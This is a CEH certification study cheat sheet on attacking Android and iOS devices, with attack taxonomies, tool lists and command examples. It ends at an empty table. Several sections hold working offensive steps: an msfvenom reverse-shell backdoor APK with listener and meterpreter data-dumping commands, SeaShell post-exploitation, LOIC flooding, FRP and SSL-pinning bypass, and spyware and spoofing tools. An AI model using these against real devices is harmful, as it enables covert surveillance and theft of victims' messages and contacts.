# CEH Module 17 — Hacking Mobile Platforms: Detailed Methodology Cheat Sheet

Source: Module 17_ Hacking Mobile Platforms.pdf
Module: Hacking Mobile Platforms (Module 17 of CEH v12/AI-enhanced edition)

---

## 1. MOBILE PLATFORM ATTACK VECTORS

### 1.1 Vulnerable Areas in Mobile Business Environment
Smartphones store critical data (contact lists, passwords, calendars, login credentials). Security threats arise at different places along connectivity paths (3G/4G/5G, Bluetooth, Wi-Fi, wired computer connection) during data transmission. Mobile devices are susceptible to threats applicable to desktops, laptops, web applications, and networks.

### 1.2 OWASP Top 10 Mobile Risks - 2024

| Risk ID | Risk Name | Description |
|---------|-----------|-------------|
| **M1** | Improper Credential Usage | Insecure handling of credentials (passwords, tokens); hardcoded credentials; storing in unprotected locations; transmitting without encryption; weak authentication |
| **M2** | Inadequate Supply Chain Security | Outdated/flawed third-party components and libraries; insecure coding; weak app signing/distribution; compromised signing keys/certificates |
| **M3** | Insecure Authentication/Authorization | Weak password policies; insecure token handling; improper authorization checks; binary attacks; low-privileged session token misuse |
| **M4** | Insufficient Input/Output Validation | Inadequate validation/sanitization of inputs; SQL injection, command injection, XSS |
| **M5** | Insecure Communication | Insecure/deprecated protocols; improper SSL config; invalid SSL certificates; outdated encryption |
| **M6** | Inadequate Privacy Controls | Inadequate protection of PII (names, addresses, financial data); poor data access control |
| **M7** | Insufficient Binary Protections | Code tampering and reverse engineering; lack of protection against binary attacks |
| **M8** | Security Misconfiguration | Incorrect/incomplete security configurations; weak encryption/hashing; unprotected storage; enabled debugging; unchanged default credentials |
| **M9** | Insecure Data Storage | Plain text storage; unsecured databases; insufficient data protection; weak encryption methods |
| **M10** | Insufficient Cryptography | Weak/outdated encryption methods; poor key management; implementation flaws |

### 1.3 Anatomy of a Mobile Attack

**The Device — Browser-based Attacks:**
| Attack | Description |
|--------|-------------|
| Phishing | Fake web pages mimicking trustworthy sites to steal credentials |
| Framing | iFrame integration of malicious web page into legitimate page; clickjacking |
| Clickjacking | UI redress attack; tricks users into clicking something different from what they see |
| Man-in-the-Mobile | Malicious code intercepts OTPs sent via SMS/voice calls and relays to attacker |
| Buffer Overflow | Program writes data beyond buffer limit, overwriting adjacent memory |
| Data Caching | Attackers exploit data caches to access sensitive stored information |

**The Device — Phone/SMS-based Attacks:**
| Attack | Description |
|--------|-------------|
| Baseband Attacks | Exploit vulnerabilities in GSM/3GPP baseband processor |
| SMiShing | SMS phishing with deceptive links to malicious websites or phone numbers |

**The Device — Application-based Attacks:**
| Attack | Description |
|--------|-------------|
| Sensitive Data Storage | Weak security in app database architecture |
| No Encryption/Weak Encryption | Unencrypted or weakly encrypted data transmission |
| Improper SSL Validation | Security loopholes in SSL validation process |
| Configuration Manipulation | Exploiting external config files/libraries; unauthorized admin interface access |
| Dynamic Runtime Injection | Manipulating app runtime to bypass security locks and logic checks |
| Unintended Permissions | Misconfigured apps providing unintended permissions |
| Escalated Privileges | Exploiting design flaws/bugs to gain protected resource access |

**Other application-based attacks:** UI overlay/pin stealing, third-party code, intent hijacking, zip directory traversal, clipboard data, URL schemes, GPS spoofing, weak/no local authentication, integrity/tampering/repackaging, side-channel attack, app signing key unprotected, app transport security, XML specialization.

**The Device — OS-based Attacks:**
| Attack | Description |
|--------|-------------|
| No Passcode/Weak Passcode | Weak or no PIN/passcode/pattern lock |
| iOS Jailbreaking | Removing Apple security mechanisms; root access; removes sandbox restrictions |
| Android Rooting | Privileged control (root access) within Android subsystem |
| OS Data Caching | Dumping memory by rebooting with malicious OS |
| Passwords and Data Accessible | Decrypting iOS Keychain; exposing passwords and keys |
| Carrier-loaded Software | Pre-installed software with vulnerabilities |
| User-initiated Code | Tricking victim into installing malicious apps or clicking malicious links |

**Other OS-based attacks:** No/weak encryption, confused deputy attack, TEE/secure enclave processor, side-channel leakage, multimedia/file format parsers, kernel driver vulnerabilities, resource DoS, GPS spoofing, device lockout.

**The Network — Network-based Attacks:**
| Attack | Description | Tools |
|--------|-------------|-------|
| Wi-Fi (weak/no encryption) | Intercepting unencrypted/weakly encrypted data | Eavesdropping tools |
| Rogue Access Points | Illicit AP installed physically; hijacking legitimate user connections | Illicit AP hardware |
| Packet Sniffing | Capturing and analyzing data packets | Wireshark, Capsa Free Network Analyzer |
| MITM | Eavesdropping, intruding, reading/modifying data | MITM tools |
| Session Hijacking | Stealing valid session IDs | Session hijacking tools |
| DNS Poisoning | Substituting false IP addresses at DNS level | DNS poisoning tools |
| SSLStrip | Downgrades HTTPS to HTTP without encryption | SSLStrip |
| Fake SSL Certificates | Issuing fake SSL certificates to intercept HTTPS traffic | Certificate forgery tools |

**Other network-based attacks:** BGP hijacking, HTTP proxies.

**The Data Center/CLOUD — Web-server-based Attacks:**
| Attack | Description |
|--------|-------------|
| Platform Vulnerabilities | Exploiting OS, server software (IIS), application module vulnerabilities |
| Server Misconfiguration | Misconfigured web server allowing unauthorized access |
| XSS | Injecting client-side script into dynamic web pages |
| CSRF | Forcing victim's browser to send unintended malicious requests |
| Weak Input Validation | Server trusts input from mobile apps; forged communication bypasses validation |
| Brute-Force Attacks | Trial-and-error guessing of valid input |

**The Data Center/CLOUD — Database Attacks:**
| Attack | Description |
|--------|-------------|
| SQL Injection | Passing SQL commands through web application for backend database execution |
| Privilege Escalation | Gaining high-level access; theft of sensitive database data |
| Data Dumping | Causing database to dump some or all of its data |
| OS Command Execution | Injecting OS-level commands into queries; unrestricted/root-level access |

### 1.4 How Hackers Profit from Compromised Mobile Devices

| Category | What Hackers Can Exploit |
|----------|-------------------------|
| Surveillance | Audio, Camera, Call logs, Location, SMS messages, IoT/AI devices, Smart appliances |
| Financial | Account details, Authentication Numbers (TANs), Extortion via ransomware, Fake anti-virus, Making expensive calls, Cryptocurrency mining |
| Data Theft | Contacts, Call logs and phone number, Stealing data via app vulnerabilities, Stealing IMEI, Personal health information, Stealing passwords |
| Botnet Activity | SMS redirection, Click fraud, Sending premium-rate SMS messages, Posting to social media |
| Impersonation | Sending emails, Posting to social media |

---

## 2. MOBILE ATTACK VECTORS AND PLATFORM VULNERABILITIES

### 2.1 Mobile Attack Vectors

| Vector | Malware | Data Exfiltration | Data Tampering | Data Loss |
|--------|---------|-------------------|----------------|-----------|
| Virus and rootkit | | Extracted from data streams and email | | |
| Application modification | | Print screen and screen scraping; Copy to USB key and loss of backup | Modification by another application; Undetected tamper attempts | Unapproved physical access |
| OS modification | | | | Jailbroken device; Loss of device |

### 2.2 Mobile Platform Vulnerabilities and Risks
- Malicious apps in stores
- Mobile malware
- App sandboxing vulnerabilities
- Weak device and app encryption
- OS and app update issues
- Jailbreaking and rooting
- Mobile application vulnerabilities
- Privacy issues (Geolocation)
- Weak data security
- Excessive permissions
- Weak communication security
- Physical attacks
- Insufficient code obfuscation
- Insufficient transport layer security
- Insufficient session expiration

### 2.3 Security Issues Arising from App Stores
Attackers download legitimate apps, repackage them with malware, and upload to third-party app stores. Malicious apps can damage other applications/data and send sensitive data (call logs, photos, videos, docs) to attackers without user knowledge.

### 2.4 App Sandboxing Issues
App sandboxing limits resources an app can access. Vulnerable sandbox environments allow malicious apps to exploit sandbox vulnerabilities and breach perimeters to access other data and system resources.

### 2.5 Mobile Spam
Mobile phone spam (SMS spam, text spam, m-spam) refers to unsolicited messages sent in bulk to phone numbers/email IDs. Typical spam: advertisements with malicious links, commercial messages, prize-winning SMS with premium-rate numbers, malicious links, phishing messages.

---

## 3. SMS PHISHING (SMISHING) ATTACK

### 3.1 SMiShing Process
1. Attacker buys a prepaid SMS card using a fake identity
2. Attacker sends an SMS bait to a user (lottery message, gift voucher, online purchase, account suspension notification)
3. SMS contains malicious link or phone number
4. User clicks link considering it legitimate → redirected to attacker's phishing site
5. User provides requested information (name, phone, DOB, credit card number/PIN, CVV, SSN, email)
6. Attacker uses acquired information for identity theft, online purchases, etc.

### 3.2 Why SMS Phishing is Effective
- High open rates (SMS opened more than email)
- Trust in SMS (considered more personal/direct)
- Limited space for links and content (harder to spot phishing signs)
- Lack of security awareness (users less aware of SMS risks than email)
- Mobile device usage (less protected than desktops)
- Ease of impersonation (spoofing phone numbers)
- Urgency and action (sense of urgency prompting immediate action)
- Direct links and download prompts
- Prevalence of shortened URLs (disguise malicious links)
- Lack of anti-phishing features (SMS lacks spam filters)

### 3.3 Call Spoofing
Call spoofing manipulates caller ID to disguise as trusted source (bank, government agency).

**Call Spoofing Tools:**
| Tool | Source | Description |
|------|--------|-------------|
| **SpoofCard** | https://www.spoofcard.com | Virtual number for calls/text; conceals personal info; voice changing; background noise; send calls to voicemail; record conversations |
| **Fake Call** | https://play.google.com | Call spoofing app |
| **SpoofTel** | https://www.spooftel.com | Call spoofing service |
| **Fake Call and SMS** | https://play.google.com | Fake call and SMS app |
| **Fake Caller ID** | https://fakecallerid.io | Fake caller ID service |
| **Phone Id - Fake Caller Buster** | https://play.google.com | Fake caller ID app |

---

## 4. BLUETOOTH AND WI-FI ATTACKS

### 4.1 Bluesnarfing (Stealing Information via Bluetooth)
Bluesnarfing is theft of information from a wireless device through a Bluetooth connection. Allows attacker to access victim's contact list, emails, text messages, photos, videos, business data. Devices with Bluetooth set to "discoverable" are susceptible if vendor software has vulnerabilities.

### 4.2 Bluebugging (Taking Over a Device via Bluetooth)
Bluebugging gains remote access to target Bluetooth-enabled device and uses its features without victim's knowledge. Allows attackers to: sniff sensitive data, receive calls/text messages, intercept calls/messages, forward calls/messages, connect to Internet, access contact lists, photos, videos.

---

## 5. AGENT SMITH ATTACK
Agent Smith attacks lure victims into downloading malicious apps (games, photo editors) from third-party app stores (e.g., 9Apps). Malicious code infects or replaces legitimate apps (WhatsApp, SHAREit, MX Player) with infected versions. Appears as authentic Google product (Google Updater, Themes). Produces massive volume of fraudulent advertisements for financial gain. Steals critical information (personal info, credentials, bank details) through C&C commands.

---

## 6. SS7 VULNERABILITY EXPLOITATION

### 6.1 SS7 Overview
Signaling System 7 (SS7) allows mobile users to exchange communication through another cellular network (roaming). Operated on mutual trust between operators without authentication verification. Not isolated; attacker can exploit to perform MITM by impeding text messages and calls.

### 6.2 Threats Associated with SS7 Vulnerability
- Exposing subscriber's identity
- Revealing network identity
- Spying on and intercepting network to steal personal data
- Allowing phone tapping
- Performing DoS attacks
- Tracking geographic locations

---

## 7. SIMJACKER SIM CARD ATTACK

### 7.1 Simjacker Overview
Simjacker exploits SIM card's S@T browser (SIMalliance Toolbox Browser). Attackers capture device location, monitor calls, gather IMEI, make fraudulent/expensive calls, send premium-rate messages, force browser to connect to malicious websites, perform DoS attacks.

### 7.2 Steps in Simjacker Attack
1. Attacker sends fraudulent SMS containing hidden code/instructions from SIM Application Toolkit (STK)
2. Victim receives malicious SMS; S@T browser on SIM card automatically recognizes and processes hidden instructions
3. Injected code performs activities on device without user's consent
4. Accomplice device receives user information via SMS; attacker tracks live locations, exfiltrates device information

---

## 8. OTP HIJACKING / TWO-FACTOR AUTHENTICATION HIJACKING

### 8.1 OTP Hijacking Process
Attacker steals victim's PII data (bribing/tricking mobile store sellers, exploiting number reuse), performs social engineering on telecom providers to obtain ownership of target user's SIM (claiming device lost), requests SIM control transfer. Can also use SIM jacking attacks to infect target device's SIM with malware to intercept OTPs.

### 8.2 OTP Hijacking via Lock Screen Notifications
Attackers physically steal SMS-based OTPs by monitoring user's actions; view notifications on target's lock screen when OTP requested; use eavesdropping or trick user into lending phone for emergency call.

### 8.3 OTP Hijacking Tools

| Tool | Source | Description |
|------|--------|-------------|
| **AdvPhishing** | https://github.com | Social media phishing tool; bypasses 2FA/OTP; compatible with Linux and Termux; deploys on public networks using NGrok tunnelling and localhost tunnelling |
| **mrphish** | https://github.com | Bash-based script for phishing social media accounts with port forwarding and OTP bypassing; works on rooted and non-rooted Android devices |

---

## 9. CAMERA/MICROPHONE CAPTURE ATTACKS

### 9.1 Camfecting Attack
Camfecting is webcam capturing attack. Attacker gains access to target's camera/microphone by infecting with Remote Access Trojan (RAT). Can disable camera light to avoid detection.

**Steps in Camfecting Attack:**
1. Attacker sends phishing mail with malicious link or lures victim to malicious website
2. Victim clicks link/visits website; malware downloaded and installed; remote access granted to attacker
3. Attacker captures personal data (photos, videos)

### 9.2 Android Camera Hijack Attack
Attackers exploit Android's camera application security bypass vulnerabilities to circumvent required permissions and access victim's camera/microphone (even if device locked).

**Required Permissions:**
- android.permission.CAMERA
- android.permission.RECORD_AUDIO
- android.permission.ACCESS_COARSE_LOCATION
- android.permission.ACCESS_FINE_LOCATION

**Steps:**
1. Attacker tricks victim into downloading malicious app
2. Malicious app installs Trojan without victim's knowledge
3. Persistent connection established between victim and attacker
4. Attacker captures photos and records videos stealthily

### 9.3 Camera/Microphone Hijacking Tools

| Tool | Source | Description |
|------|--------|-------------|
| **StormBreaker** | https://www.github.com | Social engineering; captures camera/microphone; accesses location, webcam, microphone without explicit permissions |
| **CamPhish** | https://www.github.com | Camera/microphone hacking tool |
| **HACK-CAMERA** | https://www.github.com | Camera/microphone hacking tool |
| **E-TOOL** | https://github.com | Camera/microphone hacking tool |
| **CamOver** | http://www.github.com | Camera/microphone hacking tool |
| **CAM-DUMPER** | https://github.com | Camera/microphone hacking tool |

---

## 10. HACKING ANDROID OS

### 10.1 Android OS Architecture (6 sections, 5 layers)

| Layer | Components |
|-------|------------|
| **System Apps** | Dialer, email, calendar, camera, SMS messaging, web browsers, contact managers |
| **Java API Framework** | Content Providers, View System, Activity Manager, Location Manager, Package Manager, Notification Manager, Resource Manager, Telephony Manager, Window Manager |
| **Native C/C++ Libraries** | WebKit/Blink, Open Max AL, Libc, Media Framework, OpenGL|ES, Surface Manager, SQLite, FreeType, SSL |
| **Android Runtime** | Core libraries, ART (AOT, JIT, optimized GC, DEX files) |
| **Hardware Abstraction Layer (HAL)** | Audio, camera, Bluetooth, sensors modules |
| **Linux Kernel** | Audio driver, binder (IPC) driver, display driver, keypad driver, Bluetooth driver, camera driver, shared memory driver, USB driver, Flash memory driver, power management |

### 10.2 Android Device Administration API Policies

| Policy | Description |
|--------|-------------|
| Password enabled | Requires PIN or password |
| Minimum password length | Required number of characters |
| Alphanumeric password required | Combination of letters and numbers; may include symbols |
| Complex password required | Letter, numerical digit, special symbol (Android 3.0+) |
| Minimum letters required in password | Minimum letters required |
| Minimum lowercase letters required | Minimum lowercase letters |
| Minimum non-letter characters required | Minimum non-letter characters |
| Minimum numerical digits required | Minimum numerical digits |
| Minimum symbols required in password | Minimum symbols |
| Minimum uppercase letters required | Minimum uppercase letters |
| Password expiration timeout | Delta in milliseconds from when admin sets expiration |
| Password history restriction | Prevents reusing last n unique passwords |
| Maximum failed password attempts | Wrong attempts before device wipes data |
| Maximum inactivity time lock | Time before device locks screen (1-60 minutes) |
| Require storage encryption | Encryption of storage (Android 3.0+) |
| Disable camera | Camera-disabling feature (Android 4.0+) |

**Device Admin API capabilities:** Prompt user to set new password; Lock device immediately; Wipe device's data (factory defaults).

### 10.3 Android Rooting

**Rooting process:** Exploiting security vulnerabilities in device firmware; copying `su` binary to location in PATH (e.g., `/system/xbin/su`); granting executable permissions with `chmod` command.

**Rooting enables:**
- Modifying/deleting system files, modules, ROMs, kernels
- Removing carrier/manufacturer-installed applications (bloatware)
- Low-level access to hardware
- Improved performance
- Wi-Fi and Bluetooth tethering
- Installing applications on SD card
- Better user interface and keyboard

**Rooting risks:** Voiding warranty, poor performance, malware infection, "bricking" the device.

### 10.4 Rooting Android Using KingoRoot

**With PC:**
1. Download KingoRoot Android (PC Version) and install on desktop
2. Run tool and connect device with USB cable
3. Enable USB debugging mode on Android device
4. Tool installs latest drivers on PC
5. Click ROOT button

**Without PC:**
1. Enable installation from unknown sources
2. Download KingoRoot.apk on Android device
3. Install and launch KingoRoot
4. Press "One Click Root"
5. Wait for root result; attempt multiple times if failed

### 10.5 Android Rooting Tools

| Tool | Source |
|------|--------|
| **One Click Root** | https://oneclickroot.com |
| **TunesGo** | https://tunesgo.wondershare.com |
| **RootMaster** | https://root-master.com |
| **Magisk Manager** | https://magiskmanager.com |
| **KingRoot** | https://kingrootapp.net |
| **iRoot** | https://iroot-download.com |

**One Click Root steps:** Download PC version → Connect device via USB → Enable USB debugging → Run tool → Click ROOT.

### 10.6 Hacking Android Devices — Tools
drozer, zANTI, Network Spoofer, Low Orbit Ion Cannon (LOIC), DroidSheep, Orbot Proxy.

### 10.7 Identifying Attack Surfaces Using drozer

**drozer:** Discovers vulnerabilities and attack surfaces on Android devices and apps. Includes drozer agent and drozer console (CLI).

**Commands:**
```
dz> run app.package.list                           # Displays all packages
dz> run app.package.list -f [string_name]          # Retrieves package name from list
dz> run app.package.info -a [package_name]         # Retrieves basic details about package
dz> run app.package.attacksurface [package_name]   # Lists exported activities
dz> run app.activity.info -a [package_name]        # Displays details of exported activities
dz> run app.activity.start --component [package_name] [activity_name]  # Launch activity
```

### 10.8 Bypassing FRP on Android Phones Using 4ukey

**Steps:**
1. Launch 4uKey; connect locked Android device; click "Remove Google Lock (FRP)"
2. Select correct OS version of Android device
3. Click "Start" to initiate removing Google Account Lock
4. Follow onscreen instructions (enable "Always Allow From This Computer")
5. Notification: "Bypassed Google FRP Lock Successfully"

### 10.9 Hacking Networks Using zANTI
zANTI is an Android application enabling:
- Spoof MAC Address
- Create malicious Wi-Fi hotspot to capture/hijack device traffic
- Scan for open ports
- Exploit router vulnerabilities
- Password complexity audits
- MITM and DoS attack
- View, modify, redirect HTTP requests/responses
- Redirect HTTPS to HTTP; redirect HTTP request to particular IP/web page
- Insert HTML code into web pages
- Hijack sessions
- View/replace images transmitted over network
- Capture and intercept downloads

### 10.10 Hacking Networks Using Kali NetHunter
Kali NetHunter provides tools for HID keyboard attacks, BadUSB attacks, evil AP MANA attacks on Android devices. Generates custom payloads using Metasploit.

### 10.11 Launch DoS Attack Using LOIC (Low Orbit Ion Cannon)
LOIC performs UDP, HTTP, or TCP flood attacks on target IP.

**Steps:**
1. Download and install LOIC Android app
2. Launch LOIC
3. Enter target IP/URL in GET Target IP field; click GET IP
4. Select DoS attack method (UDP, HTTP, TCP radio buttons)
5. Enter port and number of threads
6. Click START to launch DoS attack

### 10.12 Hacking with Orbot Proxy
Orbot uses Tor to encrypt Internet traffic and bounce through computers worldwide; attackers hide identity while performing attacks.

### 10.13 Exploiting Android Device through ADB Using PhoneSploit Pro
ADB (Android Debug Bridge) communicates with target Android device. ADB wireless requires TCP port 5555. PhoneSploit Pro performs: screen capture, dumping system info, viewing running apps, port forwarding, installing/uninstalling apps, turning Wi-Fi On/Off.

### 10.14 Launching Man-in-the-Disk (MITD) Attack
MITD attacks applications not incorporating proper security against external storage usage.

**Steps:**
1. Victim downloads and installs legitimate app from official app store
2. Victim's device receives app update; requests code update from cloud server
3. Victim gives permission to access external storage; downloaded code stored on external storage
4. Attacker remotely monitors external storage; modifies content by injecting malicious code
5. Legitimate app fetches and runs tampered update code from external storage
6. Malicious code requests and installs fraudulent app from attacker
7. Attacker steals sensitive information or takes control of device

### 10.15 Launching Spearphone Attack
Spearphone allows Android apps to record loudspeaker data without privileges using accelerometer (motion sensor). Attackers eavesdrop on loudspeaker voice conversations, monitor voice assistants/multimedia/audio files, perform speech/speaker identification and gender classification.

### 10.16 Exploiting Android Devices Using Metasploit

**Steps:**
1. View Android exploits and payloads:
   ```
   msf > search type:exploit platform:android
   msf > search type:payload platform:android
   ```

2. Build custom payload:
   ```
   msfvenom -p android/meterpreter/reverse_tcp --platform android -a dalvik LHOST=[Local Host IP] -o Desktop/Backdoor.apk
   ```

3. Open listener:
   ```
   msf > use exploit/multi/handler
   msf > set PAYLOAD android/meterpreter/reverse_tcp
   msf > set LHOST [Local Host IP]
   msf > set LPORT [Port No]
   msf > exploit
   ```

4. Verify with meterpreter:
   ```
   sysinfo
   ```

5. Meterpreter commands to gather data:
   ```
   ipconfig
   pwd
   ps
   dump_sms
   dump_calllog
   dump_contacts
   webcam_list
   ```

### 10.17 Analyzing Android Devices

**Accessing Android Device through Shell (over Wi-Fi):**
```
adb tcpip 5555                                    # Configure device to listen on port 5555
adb connect [device_ip_address]                   # Connect over Wi-Fi
adb devices                                       # Confirm connection
adb shell                                         # Open shell on device
```

**Enumerate Installed Applications:**
```
adb shell pm list packages                        # List all applications
adb shell pm list packages -3 -f                  # List third-party applications
frida-ps -Uai                                     # List apps using Frida (-a: all, -i: installed, -U: USB)
```

**Disassemble Target App Package:**
```
apktool d [App_package].apk                       # Decode AndroidManifest.xml
tree                                              # View unpacked files
```

**Monitoring Logs:**
```
adb logcat > logcat.log                           # Store logs in .log file
```

**List Open Files:**
```
lsof -p [pid]                                     # List open files by process ID
```

**List Open Connections:**
```
netstat -p | grep [pid]                           # Obtain network activity by process ID
```

**Signing and Installing Malicious APK:**
```
keytool -genkey -v -keystore ~/.android/debug.keystore -alias signkey -keyalg RSA -keysize 2048 -validity 20000
apksigner sign --ks ~/.android/debug.keystore --ks-key-alias signkey [malicious file].apk
```

### 10.18 Other Techniques for Hacking Android Devices

**Advanced SMS Phishing (OTA Provisioning Attack):**
- Uses USB modem; tricks user into accepting malicious settings via OTA provisioning
- Requires victim's IMSI number; if unavailable, sends two messages (first with PIN, second authenticated with PIN)
- Modifies message servers, mail servers, directory servers, proxy addresses

**Bypass SSL Pinning:**
- Reverse engineering: Use Apktool to decompile/recompile; modify `checkClientTrusted` and `checkServerTrusted` functions
  ```
  apktool d [application_name.apk]
  apktool b [application_directory_name]
  ```
- Hooking: Use Frida to tamper with runtime behavior
  ```
  frida -U -l [Hooking_file.js] -f [package_name]
  ```

**Tap 'n Ghost Attack:** Exploits NFC-enabled Android devices using Tag-based Adaptive Ploy (TAP) and Ghost Touch Generator. TAP uses NFC tag emulator to trigger device to visit URL. Ghost Touch forces victim to touch cancel button acting as permit button.

### 10.19 Android Malware

| Malware | Description |
|---------|-------------|
| **Mamont** | Android banking Trojan masquerading as Chrome browser; distributed via phishing emails/spam; requests call/SMS permissions; tricks user with fake cash prize |
| **SecuriDropper** | Android malware |
| **Dwphon** | Android malware |
| **DogeRAT** | Android malware |
| **Tambir** | Android malware |
| **SoumniBot** | Android malware |

### 10.20 Android Hacking Tools

| Tool | Source | Description |
|------|--------|-------------|
| **AndroRAT** | https://github.com | Client/server remote control tool (Java client, Python server); persistent backdoor; obtains location, SIM details, IP, MAC address |
| **Ghost Framework** | https://github.com | Android post-exploitation tool using ADB; port forwarding; dump logs/apps/MAC/inet addresses/battery/network status; install/uninstall/run apps; extract APKs; remove passwords; record screen; take screenshots; extract files; emulate button presses; manage Wi-Fi; extract WPA_supplicant; shut down device |
| **hxp_photo_eye** | https://github.com | Android hacking tool |
| **Gallery Eye** | https://github.com | Android hacking tool |
| **mSpy** | https://www.mspy.com | Android hacking tool |
| **Hackingtoolkit** | https://github.com | Android hacking toolkit |
| **Social-Engineer Toolkit (SET)** | https://github.com | Social engineering toolkit |

### 10.21 Android-based Sniffers

| Tool | Source | Description |
|------|--------|-------------|
| **PCAPdroid** | https://play.google.com | Open-source; tracks/examines/blocks connections; simulates VPN to capture traffic without root; processes data locally |
| **NetCapture** | https://play.google.com | Android sniffer |
| **Intercepter-NG** | http://sniff.su | Android sniffer |
| **Packet Capture** | https://play.google.com | Android sniffer |
| **Sniffer Wicap 2 Demo** | https://www.9apps.com | Android sniffer |
| **Reqable API Testing & Capture** | https://play.google.com | API testing and capture tool |

---

## 11. HACKING IOS

### 11.1 Apple iOS Architecture (5 layers)

| Layer | Description |
|-------|-------------|
| **Cocoa Application** | Key frameworks for building iOS apps; AppKit framework; multitasking, touch input, push notifications |
| **Media** | Graphics, audio, video technologies for multimedia |
| **Core Services** | Core Foundation and Foundation frameworks; social media, iCloud, location, networking |
| **Core OS** | Low-level features; security; external hardware/network communication |
| **Kernel and Device Drivers** | Kernel, drivers, BSD, file systems, networking |

### 11.2 Jailbreaking iOS

Jailbreaking installs modified kernel patches allowing third-party apps not signed by OS vendor. Provides root access; removes sandbox restrictions.

**Risks:** Voiding warranty, poor performance, malware infection, "bricking" the device.

**Jailbreaking tools:** Hexxa Plus, Sileem, checkra1n, palera1n, Redensa.

### 11.3 Types of Jailbreaking

| Type | Description |
|------|-------------|
| **Userland Exploit** | Loophole in system application; user-level access only; no iboot-level access; patched by firmware updates |
| **iBoot Exploit** | Loophole in iBoot (third bootloader); user-level and iboot-level access; patched by firmware updates |
| **Bootrom Exploit** | Loophole in SecureROM (first bootloader); disables signature checks; user-level and iboot-level access; cannot be patched by firmware updates; requires hardware update |

### 11.4 Jailbreaking Techniques

| Technique | Description |
|-----------|-------------|
| **Untethered** | Device starts completely after reboot; kernel patched without computer |
| **Semi-tethered** | Device starts normally after reboot; no patched kernel; needs computer to use jailbroken addons |
| **Tethered** | Device may get stuck in partially started state; must be "re-jailbroken" with computer each time |
| **Semi-untethered** | Similar to semi-tethered; kernel patched using app installed on device (no computer needed) |

### 11.5 Jailbreaking iOS Using Hexxa Plus

**Steps:**
1. Go to Xookz App Store → click on Hexxa (Full)
2. Click Install button to receive configuration profile on iPhone
3. Navigate to Settings → click downloaded profile → click Install
4. Enter screen password → click Install again
5. Hexxa Plus Repo Extractor icon appears on homescreen
6. Open Hexxa Plus Repo Extractor → click Get Repos
7. Choose desired jailbreaker's repo → copy URL
8. Click Extract Repo → paste copied URL
9. Extract repo by clicking OK

### 11.6 Jailbreaking Tools

| Tool | Source |
|------|--------|
| **Redensa** | https://pangu8.com |
| **checkra1n** | https://checkra.in |
| **palera1n** | https://palera.in |
| **Zeon** | https://zeon-app.com |
| **Sileo** | https://en.sileem.com |
| **Cydia** | https://www.cydiafree.com |

### 11.7 Hacking iOS Devices

**Hacking using Spyzie:** https://spyzie.io — Hacks SMS, call logs, app chats, GPS; compatible with iPhone, iPad, iPod; remote invisible mode without jailbreaking.

**iOS Trustjacking:** Exploits "iTunes Wi-Fi Sync" feature. Victim connects phone to trusted computer infected by attacker. After clicking "Trust," attacker gets access through infected computer; continues until phone resets connection settings. Can read SMS history, deleted photos, apps; replace original apps with malicious apps.

**Post-exploitation on iOS Using SeaShell Framework:** https://github.com — iOS post-exploitation framework; exploits CoreTrust vulnerability; generates IPA files, initiates TCP listener, exploits CoreTrust bugs using TrollStore; gains interactive session using Pwny payload with TLS encryption.

**SeaShell Steps:**
```
seashell                                          # Launch SeaShell Framework
ipa patch Instagram.ipa                           # Patch IPA file with IP and port
listener on [IP address] [Port no]                # Start listener
devices -i [id]                                   # Interact with compromised device using Pwny
safari_history                                    # Access web browsing history
```

### 11.8 Analyzing and Manipulating iOS Applications

**Manipulating iOS Application Using Cycript:** http://www.cycript.org — Runtime manipulation tool; JavaScript interpreter understanding Objective-C, Objective-C++, JS; interactive console. Used for method swizzling, authentication bypass, jailbreak detection bypass.

**iOS Method Swizzling:** Modifying existing methods or adding new functionality at runtime. Steps:
1. Identify existing method selector reference to be swapped
2. Create new method with customized functionalities
3. Run application on device
4. Swap functionality by providing new method reference to Objective-C runtime

**Extracting Secrets Using Keychain Dumper:** https://github.com — Dumps secret keychains from target iOS app using binary with self-signed certificate and wildcard entitlement.

**Analyzing iOS Application Using objection:** https://github.com — Method hooking at runtime; iOS app patching, SSL pinning bypass, keychain dumping, pasteboard monitoring.

**Objection Commands:**
```
objection --gadget [AppName] explore              # Attach to target application
ios hooking watch class [Class_Name]              # Monitor method calls of a class
ios hooking watch method "-[Class_Name Method_Name]"  # Hook specific method
ios hooking set return_value "-[Class_Name iFunction_Name:]" true/false  # Change return value
ios sslpinning disable                             # Disable SSL pinning
ios jailbreak disable                              # Disable jailbreak detection
```

### 11.9 Analyzing iOS Devices

**Accessing Device Shell:**
```
ssh root@[device_ip_address]                       # Remote shell over Wi-Fi (default password: alpine)
ssh -p 2222 root@localhost                         # Shell over USB using iproxy
```

**Listing Installed Apps:**
```
frida-ps -Uai                                      # List all installed apps
```

**Network Sniffing:**
```
rvictl -s [UDID of the iOS device]                 # Create rvi0 interface on macOS
# Then use Wireshark on interface rvi0
ip.addr == 192.168.2.4 && http                     # Wireshark filter for HTTP traffic
```

**Obtain Open Connections:**
```
lsof -i                                            # List open network ports for all processes
lsof -i -a -p [pid]                                # List open network ports for specific process
```

**Process Exploration:**
```
r2 frida://usb//iGoat-Swift                        # Start r2frida session
:dm                                                # Retrieve app's memory maps
:il                                                # List binaries and libraries loaded
\e~search                                          # In-memory search
```

### 11.10 iOS Malware

| Malware | Description |
|---------|-------------|
| **GoldPickaxe** | Trojan; tricks victims via smishing/phishing claiming governmental source; installs fake service app; iOS: installs masked MDM profile for remote configuration; scans faces, identifies documents |
| **SpectralBlur** | iOS malware |
| **Mercenary Spyware** | iOS malware |
| **LightSpy** | iOS malware |
| **KingsPawn** | iOS malware |
| **Pegasus** | iOS malware |

### 11.11 iOS Hacking Tools

| Tool | Source | Description |
|------|--------|-------------|
| **Elcomsoft Phone Breaker** | https://www.elcomsoft.com | Logical and OTA acquisition of iOS devices; break encrypted backups; obtain/analyze backups, synchronized data, passwords from iCloud; GPU acceleration; decrypt iCloud Keychain and messages |
| **Enzyme** | https://github.com | iOS hacking tool |
| **Network Analyzer: net tools** | https://apps.apple.com | iOS hacking tool |
| **iOS Binary Security Analyzer** | https://github.com | iOS hacking tool |
| **iWepPRO** | https://apps.apple.com | iOS hacking tool |
| **Frida** | https://frida.re | iOS hacking tool |

---

## 12. MOBILE DEVICE MANAGEMENT (MDM)

MDM provides platforms for over-the-air or wired distribution of applications, data, and configuration settings for mobile devices. Implements enterprise-wide policies to reduce support costs, business discontinuity, and security risks.

**Basic MDM Features:**
- Uses a passcode for the device
- Remotely locks the device if lost
- Remotely wipes data in lost/stolen device
- Detects if device is rooted or jailbroken
- Enforces policies and tracks inventory
- Performs real-time monitoring and reporting

### 12.1 MDM Solutions

| Solution | Source |
|--------|--------|
